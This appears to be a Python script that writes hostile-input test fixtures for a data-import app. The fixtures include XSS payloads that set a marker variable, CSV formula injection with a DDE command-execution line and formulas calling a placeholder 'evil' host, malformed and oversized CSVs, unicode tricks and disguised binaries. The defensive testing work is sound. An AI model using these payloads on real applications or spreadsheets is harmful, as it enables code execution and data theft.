#!/usr/bin/env python3
"""Hostile-input fixtures for the release candidate. Each file is a plausible export carrying one class of attack."""
import json, os, random, struct
H = os.path.dirname(os.path.abspath(__file__)); FX = os.path.join(H, 'fx'); os.makedirs(FX, exist_ok=True)
random.seed(1)
W = lambda n, s: open(os.path.join(FX, n), 'w', encoding='utf-8', newline='').write(s)

# markers: a payload that fires sets window.__pwn. Nothing may set it.
P = ['<img src=x onerror="window.__pwn=1">', '<svg onload=window.__pwn=2>', '"><script>window.__pwn=3</script>',
     "javascript:window.__pwn=4", "<iframe srcdoc='<script>parent.__pwn=5</script>'>", '<a href="javascript:window.__pwn=6">x</a>',
     '<img src=1 onerror=window.parent.__pwn=7>', '{{constructor.constructor("window.__pwn=8")()}}',
     '${window.__pwn=9}', '<style>@import "javascript:window.__pwn=10";</style>', '<body onload=window.__pwn=11>',
     '<details open ontoggle=window.__pwn=12>', '<math><mtext><option><FAKE><option></option><mglyph><svg><mtext><style><img src=x onerror=window.__pwn=13>']

# 1 XSS in every column role: text, author, url, title, a column NAME, a reaction string, a category
rows = ['when,who,what,link,title,likes,reactions,' + P[2].replace(',', ';').replace('"', "'")]
for i in range(60):
    p = P[i % len(P)].replace('"', '""').replace(',', '&#44;')
    rows.append(f'2026-0{i%9+1}-1{i%9} 10:00,"user{i%5}{p}","post {i} {p} http://a.b/{i}","javascript:window.__pwn=14","T {p}",{i},"{p}:3 👍:{i}","c{i%4}"')
W('xss_roles.csv', '\n'.join(rows))

# 2 XSS inside nested JSON (keys and values) — the flattener and the Data & mapping table see these
recs = [{'id': str(i), 'createTimeISO': f'2026-02-{i%27+1:02d}T10:00:00Z',
         'text': f'post {i} {P[i%len(P)]}', 'authorMeta': {'name': f'u{i%4}{P[(i+1)%len(P)]}', 'fans': i * 7,
         P[(i+2)%len(P)]: 'value-in-a-key'}, 'videoMeta': {'duration': i % 60}, 'diggCount': i, 'shareCount': i % 9}
        for i in range(80)]
W('xss_json.json', json.dumps(recs))

# 3 CSV formula injection — every prefix Excel/LibreOffice treats as a formula, plus DDE
F = ['=1+1', '+1+1', '-1+1', '@SUM(1:9)', '=HYPERLINK("http://evil","click")', '\t=1+1', '\r=1+1',
     '=cmd|\' /C calc\'!A0', '=IMPORTXML("http://evil","//a")', '=WEBSERVICE("http://evil")', '0x0A=1+1', "'=1+1"]
rows = ['when,who,what,likes']
for i, f in enumerate(F * 4):
    rows.append(f'2026-03-{i%27+1:02d} 10:00,"{f}","text {f} and more",{i}')
W('formula.csv', '\n'.join(rows))

# 4 very long cells and very many columns
long_cell = 'palabra ' * 40000           # ~320 kB in one cell
rows = ['when,who,what,likes,' + ','.join(f'c{i}' for i in range(300))]
for i in range(40):
    rows.append(f'2026-04-{i%27+1:02d} 10:00,u{i%3},"{long_cell if i < 3 else "short text here"}",{i},' + ','.join(str(i + j) for j in range(300)))
W('huge_cells.csv', '\n'.join(rows))

# 5 unicode and direction tricks: RTL override, zero-width, combining, lone surrogates, NUL-ish, emoji ZWJ
U = ['‮evil.txt', 'a​‌‍b', 'e' + '́' * 200, '👨‍👩‍👧‍👦', '﻿bom-inside',
     '\u0000-ish\x01\x02', 'ß'.upper(), '𝔘𝔫𝔦𝔠𝔬𝔡𝔢', 'ا' * 50, ' line sep']
rows = ['when,who,what,likes']
for i, u in enumerate(U * 5):
    rows.append(f'2026-05-{i%27+1:02d} 10:00,"u{i%4}{u}","text {u}",{i}')
W('unicode.csv', '\n'.join(rows))

# 6 malformed CSV: unbalanced quotes, ragged rows, embedded newlines, mixed delimiters
W('malformed.csv', 'when,who,what,likes\n2026-06-01 10:00,"unclosed,text,1\n2026-06-02 10:00,u1,"two\nline ""quoted"" text",2\n'
                   '2026-06-03 10:00,u2\n2026-06-04 10:00,u3,x,4,5,6,7\n,,,\n2026-06-05 10:00,u4,"",0\n')

# 7 binary disguised as csv (PNG header), and a real zip
open(os.path.join(FX, 'binary.csv'), 'wb').write(b'\x89PNG\r\n\x1a\n' + struct.pack('>I', 13) + b'IHDR' + os.urandom(4096))
open(os.path.join(FX, 'empty.csv'), 'wb').write(b'')
W('header_only.csv', 'when,who,what,likes\n')

# 8 a file whose column names collide with the app's derived names
W('collide_derived.csv', 'when,who,what,engagement,post_type,text_length,overperformance,engagement_percentile\n' +
  '\n'.join(f'2026-07-{i%27+1:02d} 10:00,u{i%3},text {i},{i},photo,{i},{i},{i}' for i in range(50)))
print('fixtures:', sorted(os.listdir(FX)))
